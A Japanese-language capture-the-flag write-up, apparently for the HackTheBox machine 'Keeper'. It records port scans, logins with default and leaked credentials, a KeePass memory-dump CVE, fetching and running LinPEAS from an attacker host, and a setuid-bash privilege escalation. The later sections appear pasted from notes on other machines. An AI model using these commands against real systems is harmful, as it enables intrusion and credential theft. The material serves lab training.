# Machine - keeper


```text
#script無し、全探索
nmap  -Pn -p- --min-rate 5000 -oN nmap.txt keeper.htb 
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

# その後、ポート指定して、スクリプト検索
nmap -sV -sC -Pn -p 22,80 --min-rate 5000 -oN nmap.txt keeper.htb

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 35:39:d4:39:40:4b:1f:61:86:dd:7c:37:bb:4b:98:9e (ECDSA)
|_  256 1a:e9:72:be:8b:b1:05:d5:ef:fe:dd:80:d8:ef:c0:66 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

UDP
$ sudo nmap -sU -top-ports 20 keeper.htb
```


## Access

サイトに行くと、ticketsサブドメインのリンクあり。
/etc/hostsに追加する。

リンク先にいくと、ログインページあり。

[request tracker](https://bestpractical.com/request-tracker)というサービスのようだ。

RT ver 4.4.4が動作している模様。

root/passwordでログインできた。

Attachment 1,3,4 はセキュリティの問題で削除されたとのこと。
```Attachment1
From: root@localhost
Date: Wed, 24 May 2023 12:37:17 +0200
X-RT-Interface: Web
MIME-Version: 1.0
Content-Transfer-Encoding: binary
Content-Type: text/html; charset="utf-8"
Content-Disposition: inline
Message-ID: <rt-4.4.4+dfsg-2ubuntu1-1803-1684924637-417.0-0-0@keeper.htb>
Subject: Issue with Keepass Client on Windows
To: rt@keeper.htb
X-Mailer: MIME-tools 5.509 (Entity 5.509)
X-RT-Original-Encoding: utf-8
Content-Length: 166

Lise,<br />
<br />
Attached to this ticket is a crash dump of the keepass program. Do I need to update the version of the program first...?<br />
<br />
Thanks!&nbsp;
```

```Attachment2
From: "The default queue" <rt@keeper.htb>
In-Reply-To:
Precedence: bulk
Content-Type: multipart/alternative; boundary="----------=_1684924638-1803-1"
X-RT-Loop-Prevention: tickets.keeper.htb
X-Managed-BY: RT 4.4.4+dfsg-2ubuntu1 (http://www.bestpractical.com/rt/)
Subject: [tickets.keeper.htb #300000] AutoReply: Issue with Keepass Client on Windows
X-RT-Originator: root@localhost
References: <RT-Ticket-300000@keeper.htb>
Date: Wed, 24 May 2023 12:37:18 +0200
MIME-Version: 1.0
Reply-To: rt@keeper.htb
Content-Transfer-Encoding: 8bit
X-RT-Ticket: tickets.keeper.htb #300000
Message-ID: <rt-4.4.4+dfsg-2ubuntu1-1803-1684924638-659.300000-7-0@keeper.htb>
Auto-Submitted: auto-replied
To: webmaster@keeper.htb
Content-Length: 0

Subject: AutoReply: Issue with Keepass Client on Windows
Content-Type: text/plain; charset="utf-8"
X-RT-Original-Encoding: utf-8
Content-Length: 862

Greetings,

This message has been automatically generated in response to the creation of a
trouble ticket regarding Issue with Keepass Client on Windows, a summary of
which appears below.

There is no need to reply to this message right now. Your ticket has been
assigned an ID of [tickets.keeper.htb #300000].

Please include the string [tickets.keeper.htb #300000] in the subject line of
all future correspondence about this issue. To do so, you may reply to this
message.

Thank you,

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Lise,

Attached to this ticket is a crash dump of the keepass program. Do I need to
update the version of the program first...?

Thanks! 
Content-Type: text/html; charset="utf-8"
X-RT-Original-Encoding: utf-8
Content-Length: 712

<p>Greetings,</p>

<p>This message has been automatically generated in response to the
creation of a trouble ticket regarding <b>Issue with Keepass Client on Windows</b>,
a summary of which appears below.</p>

<p>There is no need to reply to this message right now. Your ticket has been
assigned an ID of <b>[tickets.keeper.htb #300000]</b>.</p>

<p>Please include the string <b>[tickets.keeper.htb #300000]</b>
in the subject line of all future correspondence about this issue. To do so,
you may reply to this message.</p>

<p>Thank you,<br/>
</p>

<hr/>
Lise,<br>
<br>
Attached to this ticket is a crash dump of the keepass program. Do I need to update the version of the program first...?<br>
<br>
Thanks! 
```


```Attachment3
Subject: AutoReply: Issue with Keepass Client on Windows
Content-Type: text/plain; charset="utf-8"
X-RT-Original-Encoding: utf-8
Content-Length: 862

Greetings,

This message has been automatically generated in response to the creation of a
trouble ticket regarding Issue with Keepass Client on Windows, a summary of
which appears below.

There is no need to reply to this message right now. Your ticket has been
assigned an ID of [tickets.keeper.htb #300000].

Please include the string [tickets.keeper.htb #300000] in the subject line of
all future correspondence about this issue. To do so, you may reply to this
message.

Thank you,

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Lise,

Attached to this ticket is a crash dump of the keepass program. Do I need to
update the version of the program first...?

Thanks! 
```

```Attachment4
Content-Type: text/html; charset="utf-8"
X-RT-Original-Encoding: utf-8
Content-Length: 712

<p>Greetings,</p>

<p>This message has been automatically generated in response to the
creation of a trouble ticket regarding <b>Issue with Keepass Client on Windows</b>,
a summary of which appears below.</p>

<p>There is no need to reply to this message right now. Your ticket has been
assigned an ID of <b>[tickets.keeper.htb #300000]</b>.</p>

<p>Please include the string <b>[tickets.keeper.htb #300000]</b>
in the subject line of all future correspondence about this issue. To do so,
you may reply to this message.</p>

<p>Thank you,<br/>
</p>

<hr/>
Lise,<br>
<br>
Attached to this ticket is a crash dump of the keepass program. Do I need to update the version of the program first...?<br>
<br>
Thanks! 
```

```Attachment5
From: "Enoch Root" <rt@keeper.htb>
In-Reply-To:
Precedence: bulk
Content-Type: multipart/alternative; boundary="----------=_1684924638-1803-2"
X-RT-Loop-Prevention: tickets.keeper.htb
X-Managed-BY: RT 4.4.4+dfsg-2ubuntu1 (http://www.bestpractical.com/rt/)
Subject: [tickets.keeper.htb #300000] Issue with Keepass Client on Windows
X-RT-Originator: root@localhost
References: <RT-Ticket-300000@keeper.htb>
Date: Wed, 24 May 2023 12:37:18 +0200
MIME-Version: 1.0
Reply-To: rt@keeper.htb
Content-Transfer-Encoding: 8bit
X-RT-Ticket: tickets.keeper.htb #300000
Message-ID: <rt-4.4.4+dfsg-2ubuntu1-1803-1684924638-1810.300000-8-0@keeper.htb>
To: lnorgaard@keeper.htb
Content-Length: 0

RT-Attach-Message: yes
Content-Type: text/plain; charset="utf-8"
X-RT-Original-Encoding: utf-8
Content-Length: 453

Wed May 24 12:37:18 2023: Request 300000 was acted upon by root.

Transaction: Ticket created by root
Queue: General
Subject: Issue with Keepass Client on Windows
Owner: lnorgaard
Requestors: webmaster@keeper.htb
Status: new
Ticket URL: http://keeper.htb/rt/Ticket/Display.html?id=300000



Lise,

Attached to this ticket is a crash dump of the keepass program. Do I need to
update the version of the program first...?

Thanks! 
Content-Type: text/html; charset="utf-8"
X-RT-Original-Encoding: utf-8
Content-Length: 954

<b>Wed May 24 12:37:18 2023: Request <a href="http://keeper.htb/rt/Ticket/Display.html?id=300000">300000</a> was acted upon by root.</b>
<br>
<table border="0">
<tr><td align="right"><b>Transaction:</b></td><td>Ticket created by root</td></tr>
<tr><td align="right"><b>Queue:</b></td><td>General</td></tr>
<tr><td align="right"><b>Subject:</b></td><td>Issue with Keepass Client on Windows </td></tr>
<tr><td align="right"><b>Owner:</b></td><td>lnorgaard</td></tr>
<tr><td align="right"><b>Requestors:</b></td><td>webmaster@keeper.htb</td></tr>
<tr><td align="right"><b>Status:</b></td><td>new</td></tr>
<tr><td align="right"><b>Ticket URL:</b></td><td><a href="http://keeper.htb/rt/Ticket/Display.html?id=300000">http://keeper.htb/rt/Ticket/Display.html?id=300000</a></td></tr>
</table>
<br/>
<br/>
Lise,<br>
<br>
Attached to this ticket is a crash dump of the keepass program. Do I need to update the version of the program first...?<br>
<br>
Thanks! 
```

### ユーザー名

nameがユーザーIDっぽい
```
#	Name	Real Name	Email Address	Status
27 	lnorgaard 	Lise Nørgaard 	lnorgaard@keeper.htb 	Enabled
14 	root 	Enoch Root 	root@localhost 	Enabled

```

lnorgaard のユーザー情報に下記記述あり。

> New user. Initial password set to Welcome2023!


SSHで ログインできた。
ID. lnorgaard 
PW  Welcome2023!


## 管理者権限を取得

keepassのダンプファイルがzipにかためておいてあった。

メモリダンプでマスターパスワードが復元できる脆弱性 ([CVE-2023-32784](https://nvd.nist.gov/vuln/detail/CVE-2023-32784))があるとのこと。
https://forest.watch.impress.co.jp/docs/news/1501981.html
https://github.com/vdohney/keepass-password-dumper


```
lnorgaard@keeper:~$ unzip RT30000.zip -d tmp
Archive:  RT30000.zip
  inflating: tmp/KeePassDumpFull.dmp  
 extracting: tmp/passcodes.kdbx 


lnorgaard@keeper:~/tmp$ file ./KeePassDumpFull.dmp 
./KeePassDumpFull.dmp: Mini DuMP crash report, 16 streams, Fri May 19 13:46:21 2023, 0x1806 type

lnorgaard@keeper:~/tmp$ file passcodes.kdbx 
passcodes.kdbx: Keepass password database 2.x KDBX
```


### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

```
# Output to file
./linpeas.sh -a > /dev/shm/linpeas.txt #Victim
less -r /dev/shm/linpeas.txt #Read with colors
```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。

### bashのセットUIDビット

```
chmod u+s /usr/bin/bash
```

-pオプションをつけることで、bashの所有者rootとしてログインできる。
```victim
sau@pc:~$ bash -p
bash-5.0# 
```